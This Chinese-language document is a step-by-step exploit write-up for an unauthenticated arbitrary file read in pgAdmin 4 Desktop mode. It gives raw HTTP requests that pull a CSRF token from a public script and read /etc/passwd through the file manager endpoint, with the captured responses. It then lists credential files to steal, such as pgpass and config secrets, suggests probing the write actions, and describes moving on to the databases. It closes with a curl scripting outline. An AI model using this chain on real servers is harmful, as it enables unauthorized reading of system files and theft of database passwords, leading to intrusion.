# pgAdmin 4 v9.15 Desktop 模式 未授权任意文件读取

## 0. 指纹/前置确认
# 无鉴权即可访问首页与静态 JS，说明很可能跑在 Desktop 模式
GET /  -> 200（pgAdmin 登录页或直接进 panel）
GET /browser/js/utils.js?ver=91500 -> 200 application/javascript

关键：utils.js 是**公开静态资源**，但它里面渲染了本会话的 CSRF token。
服务端校验 CSRF 是为了防跨站，而不是做认证 —— 所以「拿到 token」这一步不需要任何凭据。

## 1. 原始请求（实测报文）

### 1.1 建立会话并取出 token
```
GET /browser/js/utils.js?ver=91500 HTTP/1.1
Host: TARGET:5050
```
响应头里 Set-Cookie: pga4_session=<sid>; 正文:
```
pgAdmin['csrf_token_header'] = 'X-pgA-CSRFToken';
pgAdmin['csrf_token'] = 'IjNkMDNiYzdl...(签名 token)';
```

### 1.2 确认未授权且为 admin 上下文
```
GET /about/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<same>
X-pgA-CSRFToken: <token>
Accept: application/json
```
```
HTTP/1.1 200 OK
{"data":{"app_mode":"Desktop","admin":true,
         "current_user":"pgadmin4@pgadmin.org",
         "os_details":"Alpine Linux ..."}}
```
`admin: true` + `app_mode: Desktop` 是本条成立的核心判据。

### 1.3 任意文件读取（无需 trans_id）
```
POST /file_manager/load_file/ HTTP/1.1
Host: TARGET:5050
Cookie: pga4_session=<same>
X-pgA-CSRFToken: <token>
Content-Type: application/json

{"file_name":"/etc/passwd"}
```
```
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 861

root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
...
```

其它实测回显：
- `{"file_name":"/etc/hostname"}` -> `c8a3b0d2da29`
- `{"file_name":"/etc/os-release"}` -> `NAME="Alpine Linux" ID=alpine VERSION_ID=3.23.4`

说明文件读取发生在 **pgAdmin 容器内部**（Alpine），读到的是容器的文件系统。

## 2. 利用思路（只读，不越权写）
/file_manager/ 家族通常同时提供 save_file / create / delete 等动作，
既然 load_file 未授权可用，同一 token 下可以继续试探写路径（例如把内容写到
/var/lib/pgadmin/storage/... 或 config），但要先确认 action 存在再动手，不要盲写。

优先读取的高价值文件：
```
/var/lib/pgadmin/pgadmin4.db            # 用户/服务器配置 SQLite
/var/lib/pgadmin/storage/<u>_<d>/pgpass  # 数据库明文口令
/pgadmin4/config_local.py               # SECRET_KEY / MASTER_PASSWORD_REQUIRED
/proc/self/environ
/root/.pgpass
```
拿到 pgpass 或 pgadmin4.db 后即可横向连数据库，这是本漏洞的主要落点。

## 3. 脚本化（bash，同一 cookie jar）
见 usage 字段。核心就是：`curl -c jar utils.js` -> 解析 token -> `curl -b jar -H X-pgA-CSRFToken` 打 load_file。

## 4. 排错
- 403/400：token 与 pga4_session 不配套（换 jar / 并发请求），重来一次。
- 401 或跳登录：目标不是 Desktop 模式，链路不成立。
- 200 但 body 是 HTML 错误页：路径写错或该文件不可读，换 /etc/passwd 复测。
